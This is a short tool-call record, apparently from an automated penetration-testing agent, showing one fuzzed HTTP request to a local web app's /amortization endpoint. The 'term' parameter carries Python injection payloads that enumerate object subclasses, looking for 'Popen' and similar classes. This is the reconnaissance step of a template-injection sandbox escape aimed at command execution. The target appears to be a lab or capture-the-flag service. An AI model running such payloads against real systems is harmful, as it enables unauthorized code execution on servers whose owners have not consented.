# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"max-body-size":100,"max-requests":4,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["[c.__name__ for c in ().__class__.__base__.__subclasses__()].count(%27catch_warnings%27)","[c.__name__ for c in ().__class__.__base__.__subclasses__()].count(%27Popen%27)","[c.__name__ for c in ().__class__.__base__.__subclasses__()].count(%27flask%27)","[c.__name__ for c in ().__class__.__base__.__subclasses__()].count(%27CausedBySSLError%27)"]}},"identifier":"locate_subclass"}
```

